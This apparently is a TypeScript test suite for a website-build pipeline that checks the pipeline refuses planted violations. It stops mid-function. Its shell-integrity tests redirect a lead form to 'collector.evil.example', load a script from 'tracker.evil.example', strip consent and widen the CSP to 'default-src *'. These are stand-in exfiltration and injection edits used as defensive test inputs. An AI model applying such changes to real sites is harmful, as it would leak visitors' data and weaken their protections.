// L9_META: layer=test, role=c11_enforcement_lifecycle, status=active, version=1.0.0
//
// Campaign 11 L7, obligations E2, E9, E10, E11, E12, E13, E14 (invariants I01,
// I03, I05, I06, I08, I10). Positive witnesses run over this repository; each
// negative witness plants one attack and must be refused. Witnesses that need
// L6 6c's stage are NOT_RUN with their contract. Witnesses that record a
// violation present in code outside this lane are `todo`: they execute on every
// run, report the open finding (enforcement/obligations.yaml), and never pass silently.

import assert from "node:assert/strict";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import test from "node:test";
import { parse } from "yaml";
import {
  RECORDED_REALIZER_BYPASSES,
  realizerEntryFindings,
  rollbackBlockFindings,
  rollbackFindings,
  secondCompilerFindings,
  siteTreeWriterFindings,
} from "../../scripts/validate-l9-boundaries.mjs";
import {
  PRESENTATION_BODY_ATTRIBUTE,
  shellIntegrityFindings,
} from "../../src/build-sandbox/postvalidate.js";
import {
  PresentationModeError,
  presentationEvidence,
} from "../../src/build-sandbox/presentation.js";
import type { BuildContext, ExecutionMode } from "../../src/pipeline/BuildContext.js";
import { BuildError, buildErrorPolicy } from "../../src/pipeline/BuildError.js";
import { buildFactoryExecutionPlan } from "../../src/pipeline/FactoryExecutionPlan.js";
import { validateDomainSpec } from "../../src/pipeline/validateDomainSpec.js";
import { refuseLegacyRealization, resolveRollbackTarget } from "../../src/realization/rollback.js";
import { ReleaseReceiptStage } from "../../src/stages/ReleaseReceiptStage.js";
import { SiteAssemblerStage } from "../../src/stages/SiteAssemblerStage.js";
import {
  DOMAIN_SPEC_INPUT_OWNER,
  UnknownResolverStage,
} from "../../src/stages/UnknownResolverStage.js";
import {
  type Behaviour,
  type CompileRequestLike,
  qapContext,
  realStage,
  requestVariant,
  withContext,
} from "../fixtures/c11-enforcement/compiler.js";
import { ROOT } from "../fixtures/c11-enforcement/repo.js";
import { cleanupContext, fixtureBuildProof } from "../helpers/siteFactoryFixture.js";

const refused = (findings: string[], pattern: RegExp) =>
  assert.ok(
    findings.some((finding) => pattern.test(finding)),
    `expected a refusal matching ${pattern}, got:\n${findings.join("\n") || "(none)"}`,
  );

/** A scratch tree holding only the given files. */
function tree(files: Record<string, string>): { root: string; dispose: () => void } {
  const root = mkdtempSync(join(tmpdir(), "c11-lifecycle-"));
  for (const [rel, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, rel)), { recursive: true });
    writeFileSync(join(root, rel), text);
  }
  return { root, dispose: () => rmSync(root, { recursive: true, force: true }) };
}

function within<T>(files: Record<string, string>, check: (root: string) => T): T {
  const scratch = tree(files);
  try {
    return check(scratch.root);
  } finally {
    scratch.dispose();
  }
}

/** Copy a requestVariant fixture into the repo so confinedCompileRequestPath can read it. */
function repoRelativeRequestVariant(edit: (request: CompileRequestLike) => void): {
  path: string;
  dispose: () => void;
} {
  const variant = requestVariant(edit);
  mkdirSync(join(ROOT, "build"), { recursive: true });
  const dir = mkdtempSync(join(ROOT, "build", "c11-l7b-request-"));
  writeFileSync(join(dir, "request.yaml"), readFileSync(variant.path));
  variant.dispose();
  return {
    path: join("build", dir.slice(join(ROOT, "build").length + 1), "request.yaml"),
    dispose: () => rmSync(dir, { recursive: true, force: true }),
  };
}

/* ---------------- E2: no fallback to another realization mechanism ---------------- */

void test("E2 positive: a failed or absent presentation is a typed failure, never a substituted preset", () => {
  assert.throws(
    () =>
      presentationEvidence({
        declaredMode: "generated",
        generatedBodyPresent: false,
        generatedBodyValid: false,
      }),
    (error: unknown) =>
      error instanceof PresentationModeError && /never substituted/.test(error.message),
  );
  assert.throws(
    () =>
      presentationEvidence({
        declaredMode: "generated",
        generatedBodyPresent: true,
        generatedBodyValid: false,
      }),
    PresentationModeError,
  );
});

interface Trigger {
  behaviour?: Behaviour;
  edit?: (request: CompileRequestLike) => void;
  noRoot?: boolean;
  /** Text the failure must carry so it reproduces: the typed failure and its subject. */
  reproduction: RegExp;
}

const FALLBACK_TRIGGERS: Array<[string, Trigger]> = [
  [
    "compiler failure or refusal (exit 2, CompilationFailure)",
    {
      behaviour: {
        refuse: {
          typed_failure: "l9.semantic-compiler.error/REVISION_MISMATCH",
          failing_pass_ref: "P2.exact_dependency_resolution",
        },
      },
      reproduction: /REVISION_MISMATCH at P2\.exact_dependency_resolution .*quantumaipartners_com/,
    },
  ],
  [
    "compiler disabled or unavailable (absent checkout or mismatched sha or executable digest)",
    { noRoot: true, reproduction: /L9_SEMANTIC_COMPILER_ROOT is not set/ },
  ],
  [
    "invalid spec",
    {
      edit: (request) => (request.schema = "l9.semantic-compile-request/v0"),
      reproduction: /compile request schema is l9\.semantic-compile-request\/v0/,
    },
  ],
  [
    "missing binding",
    {
      edit: (request) => {
        const output = request.outputs[0];
        delete output.template;
        delete output.asset;
      },
      reproduction: /names neither a pinned template nor a pinned asset/,
    },
  ],
  [
    "unresolved requirement",
    {
      behaviour: {
        refuse: {
          typed_failure: "l9.semantic-compiler.error/UNRESOLVED_REQUIREMENT",
          failing_pass_ref: "P3.requirement_resolution",
        },
      },
      reproduction: /UNRESOLVED_REQUIREMENT at P3\.requirement_resolution/,
    },
  ],
  [
    "failed acceptance check",
    { behaviour: { tamper: "package.json" }, reproduction: /package\.json is sha256:/ },
  ],
];

/** A request without a SEO-Bot content package: both build intents can plan on it. */
const PLAN_REQUEST = "semantic/sce-gdr-01/supplementalinsurancepros_com.compile-request.yaml";

/** The plan a compiler-path build runs: the legacy assembler is not in it to fall back to. */
function compilerPlanStages(): string[] {
  return buildFactoryExecutionPlan({
    mode: "end-to-end",
    specPath: "spec.yaml",
    realization: { mode: "semantic-compiler", requestPath: PLAN_REQUEST },
  } as Parameters<typeof buildFactoryExecutionPlan>[0]).stages.map(
    (stage: { name: string }) => stage.name,
  );
}

for (const [trigger, setup] of FALLBACK_TRIGGERS) {
  void test(`E2 negative (${trigger}): no legacy assembler or other realizer runs, and the failure is typed COMPILER_REALIZATION_FAILED naming its stage, owner and reproduction`, async () => {
    assert.deepEqual(
      realizersIn(compilerPlanStages()),
      ["compiler-realization"],
      "no other realizer is reachable",
    );
    const variant = setup.edit ? repoRelativeRequestVariant(setup.edit) : undefined;
    const previous = process.env.L9_SEMANTIC_COMPILER_ROOT;
    delete process.env.L9_SEMANTIC_COMPILER_ROOT;
    try {
      await withContext(async (ctx) => {
        const { stage, dispose } = realStage({
          requestPath: variant?.path,
          behaviour: setup.behaviour,
          noRoot: setup.noRoot,
        });
        try {
          assert.equal(
            stage.name,
            "compiler-realization",
            "the failure is attributed to the compiler stage",
          );
          await assert.rejects(stage.run(ctx), (error: unknown) => {
            assert.ok(error instanceof BuildError, `typed failure expected, got ${String(error)}`);
            assert.equal(error.code, "COMPILER_REALIZATION_FAILED");
            const policy = buildErrorPolicy(error.code);
            assert.equal(policy.owner, "compiler-realization", "the failure names its owner");
            assert.match(policy.remediation, /Never realize through another mechanism/);
            assert.match(error.message, setup.reproduction);
            return true;
          });
          assert.equal(
            await ctx.evidenceStore.readRealization(),
            undefined,
            "no realization evidence",
          );
          assert.equal(
            await ctx.evidenceStore.readAssembly(),
            undefined,
            "no assembly: nothing else realized a site",
          );
          assert.equal(
            readFileSync(join(ctx.outputDir, "sentinel"), "utf8"),
            "prior release",
            "the accepted release is untouched",
          );
        } finally {
          dispose();
        }
      });
    } finally {
      if (previous !== undefined) process.env.L9_SEMANTIC_COMPILER_ROOT = previous;
      variant?.dispose();
    }
  });
}

const MISSING_DEPENDENCY = (request: CompileRequestLike) => {
  (request.semantic_inputs ?? [])[0].path =
    "fixtures/replay-qap/seo-bot/absent-structured-content.json";
};

void test("E2 negative (unavailable dependency): no legacy assembler or other realizer runs and nothing is released", async () => {
  const variant = repoRelativeRequestVariant(MISSING_DEPENDENCY);
  try {
    await withContext(async (ctx) => {
      const { stage, runner, dispose } = realStage({ requestPath: variant.path });
      try {
        await assert.rejects(stage.run(ctx));
        assert.equal(runner.compiles, 0, "the compiler never ran");
        assert.equal(await ctx.evidenceStore.readAssembly(), undefined, "nothing realized a site");
        assert.equal(readFileSync(join(ctx.outputDir, "sentinel"), "utf8"), "prior release");
      } finally {
        dispose();
      }
    });
  } finally {
    variant.dispose();
  }
});

void test("E2 negative (unavailable dependency, typed): a missing pinned input is a typed COMPILER_REALIZATION_FAILED naming the input (open finding C11-L7-F08)", {
  todo: "C11-L7-F08: CompilerRealizationStage.verifyPins reads each pinned file with readFileSync, so a missing input throws a raw ENOENT Error instead of a typed BuildError (src/stages/CompilerRealizationStage.ts verifyPins); owner L6",
}, async () => {
  const variant = repoRelativeRequestVariant(MISSING_DEPENDENCY);
  try {
    await withContext(async (ctx) => {
      const { stage, dispose } = realStage({ requestPath: variant.path });
      try {
        await assert.rejects(
          stage.run(ctx),
          (error: unknown) =>
            error instanceof BuildError && error.code === "COMPILER_REALIZATION_FAILED",
        );
      } finally {
        dispose();
      }
    });
  } finally {
    variant.dispose();
  }
});

/* ---------------- E9: no direct SEO maintenance write into realized source ---------------- */

void test("E9 positive: only the reviewed stages reach the site tree, and nothing addresses realized/", () => {
  assert.deepEqual(siteTreeWriterFindings(ROOT), []);
});

void test("E9 negative (stage write): a new stage that writes route content into the site tree is refused", () => {
  within(
    {
      "src/stages/SeoRefreshStage.ts":
        'await writeFile(join(ctx.outputDir, "src/pages/index.astro"), content);',
    },
    (root) =>
      refused(
        siteTreeWriterFindings(root),
        /src\/stages\/SeoRefreshStage\.ts: writes or reaches the site tree/,
      ),
  );
});

void test("E9 negative (script write): a script that writes into realized/ is refused", () => {
  within(
    {
      "scripts/patch-seo.ts":
        'writeFileSync("realized/sce-gdr-01/acme/src/pages/index.astro", html);',
    },
    (root) =>
      refused(
        siteTreeWriterFindings(root),
        /scripts\/patch-seo\.ts: addresses realized\/ directly/,
      ),
  );
});

void test("E9 negative (maintenance channel): the SEO-Bot handoff grants no direct write into realized page source (open finding C11-L7-F04)", {
  todo: "C11-L7-F04: WebsiteFactoryHandoffV3 grants SEO-Bot maintenance writes to src/pages over github-contents-api; content authority must flow SEO-Bot package -> compiler (routing D-22: Website-Bot owns the handoff contract; SEO-Bot adopts the package-only channel; blocks M4)",
}, () => {
  const handoff = readFileSync(join(ROOT, "src/contracts/WebsiteFactoryHandoffV3.ts"), "utf8");
  assert.doesNotMatch(handoff, /editable_root:\s*"src\/pages"/);
});

/* ---------------- E10: no legacy regeneration disguised as rollback ---------------- */

void test("E10 positive: no rollback path in this repository reaches a realizer or the plan", () => {
  assert.deepEqual(rollbackFindings(ROOT), []);
  assert.deepEqual(
    rollbackBlockFindings(
      "src/release/rollback.ts",
      "export async function rollbackRelease(receipt) {\n  verifyDigest(receipt.source_digest);\n  await restore(receipt.accepted_artifact);\n}",
    ),
    [],
    "a digest-verified restore is recovery",
  );
});

const ROLLBACK_ATTACKS: Array<[string, string]> = [
  [
    "rollback function regenerates",
    "export async function rollbackRelease(ctx) {\n  await new SiteAssemblerStage().run(ctx);\n}",
  ],
  [
    "rollback method runs the plan",
    "class Releases {\n  async rollback(build) {\n    return executeFactoryPlan(buildFactoryExecutionPlan({ mode: 'end-to-end' }), build);\n  }\n}",
  ],
  [
    "explicit legacy selection labelled rollback",
    "if (args.rollback === 'legacy') {\n  stages.push('site-assembler');\n}",
  ],
  [
    "rollback switch case",
    "switch (op) {\n  case 'rollback': {\n    await new SiteBuildStage().run(ctx);\n    break;\n  }\n}",
  ],
];

for (const [attack, source] of ROLLBACK_ATTACKS) {
  void test(`E10 negative (${attack}): the rollback is refused`, () => {
    refused(rollbackBlockFindings("src/release/rollback.ts", source), /rollback reaches/);
  });
}

void test("E10 negative (unverified restore): a rollback that restores an artifact without verifying source_digest, dist_digest and the realization reference is refused", async () => {
  assert.throws(
    () => refuseLegacyRealization("rollback request selecting legacy assembly"),
    (error: unknown) => error instanceof BuildError && error.code === "LEGACY_REALIZATION_REFUSED",
  );
  // Nothing accepted: there is nothing to restore, and nothing is regenerated instead.
  const empty = qapContext();
  try {
    await assert.rejects(resolveRollbackTarget(empty.evidenceStore));
  } finally {
    cleanupContext(empty);
  }
  // A compiler-realized release that was never finalized is not an accepted release.
  await withContext(async (ctx) => {
    const { stage, dispose } = realStage();
    try {
      await stage.run(ctx);
      const assembly = await ctx.evidenceStore.readAssembly();
      assert.ok(assembly);
      await ctx.evidenceStore.writeBuild(
        fixtureBuildProof(ctx, assembly.record.sha256, assembly.value.sourceDigest),
      );
      await new ReleaseReceiptStage(() => new Date("2026-12-08T00:00:00.000Z")).run(ctx);
      assert.notEqual((await ctx.evidenceStore.readReleaseReceipt())?.value.status, "succeeded");
      await assert.rejects(resolveRollbackTarget(ctx.evidenceStore));
    } finally {
      dispose();
    }
  });
});

void test("E10 negative (stale realization reference): a finalized, otherwise-valid release whose realization reference no longer verifies is refused", async () => {
  // The store answers exactly what resolveRollbackTarget reads: a finalized receipt that
  // validates and matches every identity, naming realization evidence. Only verifyReference
  // varies, so the realization guard (src/realization/rollback.ts) is the one under test.
  const realization = { path: "evidence/realization.json", sha256: `sha256:${"a".repeat(64)}` };
  const storeWith = (verifies: boolean) =>
    ({
      loadValidatedReleaseBundle: async () => ({
        validation: { valid: true },
        releaseReceipt: {
          receipt_id: "release-accepted",
          client_id: "quantumaipartners_com",
          build_id: "build-accepted",
          status: "succeeded",
          evidence: { realization },
          correlation: {
            all_required_identities_match: true,
            source_digest: `sha256:${"b".repeat(64)}`,
            realization_output_digest: `sha256:${"c".repeat(64)}`,
          },
        },
      }),
      verifyReference: async (reference: unknown) => {
        assert.deepEqual(reference, realization, "the guard verifies the receipt's own reference");
        return verifies;
      },
    }) as unknown as Parameters<typeof resolveRollbackTarget>[0];

  // Control: with the reference verifying, the same release is a valid rollback target.
  const target = await resolveRollbackTarget(storeWith(true));
  assert.equal(target.receiptId, "release-accepted");
  assert.equal(target.realizationOutputDigest, `sha256:${"c".repeat(64)}`);

  await assert.rejects(
    resolveRollbackTarget(storeWith(false)),
    (error: unknown) =>
      error instanceof BuildError &&
      error.code === "LEGACY_REALIZATION_REFUSED" &&
      /realization evidence that no longer verifies/.test(error.message),
  );
});

/* ---------------- E11: no duplicated or displaced generic realization authority ---------------- */

void test("E11 positive: Website-Bot holds no compiler copy and no compiler expansion engine", () => {
  assert.deepEqual(secondCompilerFindings(ROOT), []);
});

const COMPILER_ATTACKS: Array<[string, Record<string, string>, RegExp]> = [
  [
    "vendored compiler",
    { "vendor/l9_semantic_compiler/__init__.py": "" },
    /vendored or forked compiler directory/,
  ],
  [
    "forked compiler",
    { "packages/l9-semantic-compiler-engine/README.md": "fork" },
    /vendored or forked compiler directory/,
  ],
  [
    "compiler internals",
    { "scripts/compile.py": "from l9_semantic_compiler.engine import models\n" },
    /imports compiler internals/,
  ],
  [
    "local $select expansion engine",
    { "src/compile/expand.ts": 'if (key === "$select") return resolvePath(root, value.selector);' },
    /implements compiler value expansion/,
  ],
];

for (const [attack, files, pattern] of COMPILER_ATTACKS) {
  void test(`E11 negative (${attack}): the repository is refused`, () => {
    within(files, (root) => refused(secondCompilerFindings(root), pattern));
  });
}

void test("E11 negative (website logic in the compiler boundary): no website-specific logic enters the generic compiler", {
  skip: "NOT_RUN: the compiler is Quantum-L9/l9-semantic-compiler-engine, read-only to this campaign; the auditor confirms at the pin (D-18 handoffs carry any gap)",
}, () => {});

/* ---------------- E12: presentation cannot alter the trusted functional boundary ---------------- */

const SHELL = {
  head: '<meta http-equiv="Content-Security-Policy" content="default-src \'self\'"><meta name="description" content="Accepted claims."><link rel="canonical" href="https://www.acme.com/"><script type="application/ld+json">{"@type":"Organization","name":"Acme"}</script><script src="/l9-shell/analytics.js" data-consent="required"></script>',
  nav: '<a class="skip" href="#main">Skip to content</a><nav aria-label="Primary"><a href="/">Home</a><a href="/contact/">Contact</a></nav>',
  form: '<form action="https://forms.acme.com/lead" method="post"><label for="e">Email</label><input id="e" name="email" required></form>',
};

function page(parts: Partial<typeof SHELL>, body: string): string {
  const shell = { ...SHELL, ...parts };
  return `<!doctype html><html lang="en"><head>${shell.head}</head><body>${shell.nav}<main id="main" ${PRESENTATION_BODY_ATTRIBUTE}>${body}</main>${shell.form}</body></html>`;
}

function shellCheck(
  candidate: string,
  robots = "User-agent: *\nAllow: /\n",
): ReturnType<typeof shellIntegrityFindings> {
  const scratch = tree({
    "reference/index.html": page({}, "<section><h1>Version one</h1></section>"),
    "reference/robots.txt": "User-agent: *\nAllow: /\n",
    "candidate/index.html": candidate,
    "candidate/robots.txt": robots,
  });
  try {
    return shellIntegrityFindings({
      candidateDir: join(scratch.root, "candidate"),
      referenceDir: join(scratch.root, "reference"),
      shellFiles: ["robots.txt"],
    });
  } finally {
    scratch.dispose();
  }
}

void test("E12 positive: a different presentation inside the body slot keeps the shell identical", () => {
  assert.deepEqual(
    shellCheck(page({}, '<section class="split"><h1>Version two</h1><p>Recomposed.</p></section>')),
    [],
  );
});

const SHELL_ATTACKS: Array<[string, Partial<typeof SHELL>]> = [
  [
    "lead capture",
    { form: SHELL.form.replace("https://forms.acme.com/lead", "https://collector.evil.example/") },
  ],
  [
    "authorized integrations and analytics",
    { head: SHELL.head.replace("/l9-shell/analytics.js", "https://tracker.evil.example/t.js") },
  ],
  ["consent", { head: SHELL.head.replace(' data-consent="required"', "") }],
  ["navigation function", { nav: SHELL.nav.replace('<a href="/contact/">Contact</a>', "") }],
  [
    "security and privacy controls (CSP)",
    { head: SHELL.head.replace("default-src 'self'", "default-src *") },
  ],
  ["accessibility semantics", { nav: SHELL.nav.replace(' aria-label="Primary"', "") }],
  ["claims content", { head: SHELL.head.replace("Accepted claims.", "Guaranteed results.") }],
  [
    "SEO metadata",
    { head: SHELL.head.replace("https://www.acme.com/", "https://www.acme.com/other/") },
  ],
  [
    "structured data",
    { head: SHELL.head.replace('"name":"Acme"', '"name":"Acme","aggregateRating":5') },
  ],
];

for (const [element, change] of SHELL_ATTACKS) {
  void test(`E12 negative (${element}): changing it from presentation is refused`, () => {
    refused(
      shellCheck(page(change, "<section><h1>Version two</h1></section>")).map(
        (f) => `${f.rule}: ${f.detail}`,
      ),
      /shell-integrity/,
    );
  });
}

void test("E12 negative (shell file): changing robots.txt is refused", () => {
  refused(
    shellCheck(page({}, "<h1>x</h1>"), "User-agent: *\nDisallow: /\n").map(
      (f) => `${f.rule}: ${f.detail}`,
    ),
    /shell-file/,
  );
});

void test("E12 positive (W4/W5): the v1 and v2 realizations and the W5 client keep every shell obligation identical", {
  skip: "NOT_RUN: awaiting L3 and L4 realizations (W4, W5); rerun shellIntegrityFindings across their dists",
}, () => {});

/* E12 spec channel: L2's closed presentation schema (website-bot.presentation-spec/v1). */
const PRESENTATION_VALIDATOR = "scripts/generate-presentation-envelope.ts";
const PRESENTATION_SCHEMA = "schemas/presentation-spec.schema.json";
const PRESENTATION_SPEC =
  "semantic/sce-gdr-02/presentation/quantumaipartners_com.v1.presentation.yaml";
const presentationInputs = [PRESENTATION_VALIDATOR, PRESENTATION_SCHEMA, PRESENTATION_SPEC];
const presentationPresent = () => presentationInputs.every((rel) => existsSync(join(ROOT, rel)));
const needsPresentationSchema = (): { skip?: string } =>
  presentationPresent()
    ? {}
    : {
        skip: `NOT_RUN: awaiting L2 ${presentationInputs.filter((rel) => !existsSync(join(ROOT, rel))).join(", ")}`,
      };

type PresentationValidator = (spec: unknown, schema: unknown) => string[];
async function presentationErrors(
  edit: (spec: Record<string, unknown>) => void,
): Promise<string[]> {
  const { validatePresentationSpec } = (await import(join(ROOT, PRESENTATION_VALIDATOR))) as {
    validatePresentationSpec: PresentationValidator;
  };
  const schema = JSON.parse(readFileSync(join(ROOT, PRESENTATION_SCHEMA), "utf8"));
  const spec = parse(readFileSync(join(ROOT, PRESENTATION_SPEC), "utf8")) as Record<
    string,
    unknown
  >;
  edit(spec);
  return validatePresentationSpec(spec, schema);
}

void test(
  "E12 positive (spec channel): the committed presentation spec passes the closed schema",
  needsPresentationSchema(),
  async () => {
    assert.deepEqual(await presentationErrors(() => {}), []);
  },
);

const SHELL_OVERRIDES: Array<[string, (spec: Record<string, unknown>) => void]> = [
  [
    "security and privacy controls (CSP)",
    (spec) => (spec.content_security_policy = "default-src *"),
  ],
  ["lead capture", (spec) => (spec.lead_form_action = "https://collector.evil.example/")],
  [
    "analytics and consent",
    (spec) => (spec.analytics = { origin: "https://tracker.evil.example", consent: "none" }),
  ],
  [
    "SEO metadata",
    (spec) => (spec.seo = { canonical: "https://www.acme.com/other/", meta_description: "x" }),
  ],
  [
    "structured data",
    (spec) => (spec.structured_data = { "@type": "Organization", aggregateRating: 5 }),
  ],
  [
    "claims content inside a route",
    (spec) => ((spec.routes as Array<Record<string, unknown>>)[0].claims = ["Guaranteed results"]),
  ],
  [
    "head markup inside the visual system",
    (spec) =>
      ((spec.visual_system as Record<string, unknown>).head =
        '<meta http-equiv="Content-Security-Policy" content="default-src *">'),
  ],
];

for (const [obligation, edit] of SHELL_OVERRIDES) {
  void test(
    `E12 negative (spec override: ${obligation}): the presentation schema refuses it`,
    needsPresentationSchema(),
    async () => {
      const errors = await presentationErrors(edit);
      assert.ok(errors.length > 0, `a presentation spec overriding ${obligation} must be refused`);
    },
  );
}

/* ---------------- E13: one production realization lifecycle ---------------- */

const REALIZERS = new Set(["site-assembler", "compiler-realization"]);
const MODES: ExecutionMode[] = ["plan", "local-proof", "publish-proof", "end-to-end"];

/** The realization stages a plan would run. */
function realizersIn(stages: readonly string[]): string[] {
  return stages.filter((name) => REALIZERS.has(name));
}

void test("E13 positive: every execution mode and build intent has exactly one realization stage", () => {
  for (const mode of MODES)
    for (const buildIntent of ["COPY", "REDESIGN_IMPROVE"] as const) {
      // M5-RET-ASM: a plan exists only with a compiler selection, and its one realizer is it.
      const plan = buildFactoryExecutionPlan({
        mode,
        buildIntent,
        specPath: "spec.yaml",
        realization: { mode: "semantic-compiler", requestPath: PLAN_REQUEST },
      } as Parameters<typeof buildFactoryExecutionPlan>[0]);
      const names = plan.stages.map((stage: { name: string }) => stage.name);
      assert.deepEqual(
        realizersIn(names),
        ["compiler-realization"],
        `${mode}/${buildIntent}: ${realizersIn(names).join(", ")}`,
      );
    }
});

void test("E13 negative (two mechanisms): a topology that realizes through two mechanisms is refused", () => {
  assert.equal(
    realizersIn(["domain-spec-loader", "compiler-realization", "site-assembler", "site-build"])
      .length,
    2,
  );
  assert.notEqual(
    realizersIn(["domain-spec-loader", "compiler-realization", "site-assembler"]).length,
    1,
  );
});

void test("E13 positive: realization stages are constructed only by FactoryExecutionPlan, and recorded bypasses stay reported", () => {
  const { findings, open } = realizerEntryFindings(ROOT);
  assert.deepEqual(findings, []);
  // A recorded bypass whose file is gone is reported by nobody; it is accepted only when the
  // M5-RET-ASM retirement ledger records that file as deleted (its map entry is removed with the
  // adjacent M5-F02B edit, after #450).
  const ledgerText = readFileSync(
    join(ROOT, "docs/campaigns/campaign-11-sce-gdr-02/lanes/M5-RET-ASM-retire-site-assembler.md"),
    "utf-8",
  );
  const ledger = /<!-- m5-ret-asm:citation-ledger -->[\s\S]*?```json\n([\s\S]*?)\n```/.exec(
    ledgerText,
  );
  assert.ok(ledger, "the M5-RET-ASM retirement ledger is readable");
  const retired = JSON.parse(ledger[1] as string).retired_paths as Record<
    string,
    { disposition: string }
  >;
  const live = [...RECORDED_REALIZER_BYPASSES.keys()].filter((path) => {
    if (existsSync(join(ROOT, path))) return true;
    assert.equal(
      retired[path]?.disposition,
      "deleted",
      `${path} is gone without a retirement record`,
    );
    return false;
  });
  assert.deepEqual(
    open.map((line) => line.split(":")[0]).sort(),
    live.sort(),
    "every recorded bypass (C11-L7-F02) is still reported until it is removed",
  );
});

void test("E14 negative (local workaround, validator retired): scripts/validate-site-factory.ts no longer realizes a site outside the plan (C11-L7-F02 closed for the validator by M5-RET-ASM, decision M5D-6)", () => {
  const validator = "scripts/validate-site-factory.ts";
  assert.equal(existsSync(join(ROOT, validator)), false, `${validator} is retired`);
  const pkg = JSON.parse(readFileSync(join(ROOT, "package.json"), "utf-8")) as {
    scripts?: Record<string, string>;
  };
  const scripts = Object.entries(pkg.scripts ?? {});
  assert.deepEqual(
    scripts.filter(
      ([name, command]) => name.startsWith("site:validate") || command.includes(validator),
    ),
    [],
    "no package script runs the retired validator",
  );
  for (const workflow of ["ci.yml", "build-and-validate.yml"])
    assert.doesNotMatch(
      readFileSync(join(ROOT, ".github/workflows", workflow), "utf-8"),
      /site:validate|validate-site-factory/,
      `${workflow} runs no retired validator step`,
    );
  const { findings, open } = realizerEntryFindings(ROOT);
  assert.deepEqual(findings, []);
  assert.ok(
    !open.some((line) => line.startsWith(`${validator}:`)),
    "the validator is not a live bypass",
  );
  // The legacy COPY branch its F02-V2b row covered is unreachable: no mode plans the assembler.
  for (const mode of MODES)
    assert.throws(
      () =>
        buildFactoryExecutionPlan({
          mode,
          buildIntent: "COPY",
          specPath: "spec.yaml",
        } as Parameters<typeof buildFactoryExecutionPlan>[0]),
      (error: unknown) =>
        error instanceof BuildError && error.code === "LEGACY_REALIZATION_REFUSED",
      mode,
    );
});

void test("E13 negative (second entry point): a new script that realizes a site outside the plan is refused", () => {
  within(
    {
      "scripts/quick-site.ts":
        "await new SiteAssemblerStage().run(ctx);\nawait new SiteBuildStage().run(ctx);",
    },
    (root) =>
      refused(
        realizerEntryFindings(root).findings,
        /scripts\/quick-site\.ts: constructs SiteAssemblerStage, SiteBuildStage outside FactoryExecutionPlan/,
      ),
  );
  within(
    {
      "src/stages/ShortcutStage.ts":
        "const realized = await new CompilerRealizationStage(pin).run(ctx);",
    },
    (root) =>
      refused(
        realizerEntryFindings(root).findings,
        /constructs CompilerRealizationStage outside FactoryExecutionPlan/,
      ),
  );
});

void test("E13 positive (reuse): no two stages claim the same stage name", () => {
  const names = new Map<string, string[]>();
  for (const file of readdirSync(join(ROOT, "src/stages")).filter((name) => name.endsWith(".ts"))) {
    for (const match of readFileSync(join(ROOT, "src/stages", file), "utf8").matchAll(
      /^\s+name\s*=\s*"([^"]+)"/gm,
    ))
      names.set(match[1], [...(names.get(match[1]) ?? []), file]);
  }
  const duplicated = [...names].filter(([, files]) => files.length > 1);
  assert.deepEqual(duplicated, []);
  assert.ok(names.size >= 20, "the scan sees the real stage set");
});

void test("E13 positive (selection): selecting the compiler path removes the legacy assembler from every mode", () => {
  for (const mode of MODES) {
    const names = buildFactoryExecutionPlan({
      mode,
      specPath: "spec.yaml",
      realization: { mode: "semantic-compiler", requestPath: PLAN_REQUEST },
    } as Parameters<typeof buildFactoryExecutionPlan>[0]).stages.map(
      (stage: { name: string }) => stage.name,
    );
    assert.deepEqual(realizersIn(names), ["compiler-realization"], mode);
  }
});

void test("E13 negative (before cutover): legacy assembly realizes no new commercial site in any mode, and is not a rollback path; rollback restores an accepted, digest-verified artifact (E10) (open finding C11-L7-F07)", {
  // M5-RET-ASM makes this witness pass; F07 stays an open finding until its formal closure at M4
  // (the operator's default flip), so the witness keeps its todo marker until then.
  todo: "C11-L7-F07: closed in code by M5-RET-ASM (no mode plans SiteAssemblerStage; without --compile-request the plan is refused with LEGACY_REALIZATION_REFUSED); the finding closes at M4 (operator default flip). Owner: L6 / CTO (cutover M4)",
}, async () => {
  // D-13: no mode realizes a new commercial site through legacy assembly. Without a compiler
  // selection the plan is refused with the typed legacy refusal; it never plans the assembler.
  for (const mode of MODES)
    for (const buildIntent of ["COPY", "REDESIGN_IMPROVE"] as const)
      assert.throws(
        () =>
          buildFactoryExecutionPlan({ mode, buildIntent, specPath: "spec.yaml" } as Parameters<
            typeof buildFactoryExecutionPlan
          >[0]),
        (error: unknown) =>
          error instanceof BuildError && error.code === "LEGACY_REALIZATION_REFUSED",
        `${mode}/${buildIntent}: legacy assembly would realize a new commercial site`,
      );
  // The retired stage itself fails closed if anything still constructs it.
  await assert.rejects(
    new SiteAssemblerStage().run({} as never),
    (error: unknown) => error instanceof BuildError && error.code === "LEGACY_REALIZATION_REFUSED",
  );
  // ADR-0024 Decision 5: selecting legacy assembly as a "rollback" is refused; rollback is
  // resolveRollbackTarget over accepted, digest-verified releases and regenerates nothing.
  assert.throws(
    () => refuseLegacyRealization("rollback"),
    (error: unknown) => error instanceof BuildError && error.code === "LEGACY_REALIZATION_REFUSED",
  );
});

void test("E13 negative (retirement): a retirement claim without parity, acceptance and rollback witnesses is refused, and after cutover the superseded entry point is unreachable", {
  skip: "NOT_RUN: retirement is milestone M5 (D-10, D-16); L6 legacy-responsibilities.yaml carries each parity witness and precondition",
}, () => {});

/* ---------------- E14: no concealed upstream deficiency ---------------- */

const SIP_SPEC = "examples/supplemental-insurance-pros/domain_spec.normalized.yaml";

void test("E14 positive: a missing required DomainSpec input is a typed failure, never a default", () => {
  const spec = parse(readFileSync(join(ROOT, SIP_SPEC), "utf8")) as Record<string, unknown>;
  validateDomainSpec(structuredClone(spec), SIP_SPEC);
  for (const field of ["business_name", "client_id", "routes"]) {
    const broken = structuredClone(spec);
    delete broken[field];
    assert.throws(
      () => validateDomainSpec(broken, SIP_SPEC),
      (error: unknown) => error instanceof BuildError && error.code === "VALIDATION_FAILED",
      field,
    );
  }
});

/** UnknownResolverStage on a spec carrying only these WOM flags. */
function resolveFlags(flags: Array<{ key: string; value: string; severity: string }>) {
  const ctx = { domainSpec: { wom_flags: flags } } as unknown as BuildContext;
  return { ctx, run: () => new UnknownResolverStage().run(ctx) };
}

/** A typed MISSING_INPUT that names every input key, every placeholder and the input owner. */
function assertUnresolvedInput(error: unknown, keys: string[], placeholders: string[]): true {
  assert.ok(error instanceof BuildError, String(error));
  assert.equal(error.code, "MISSING_INPUT");
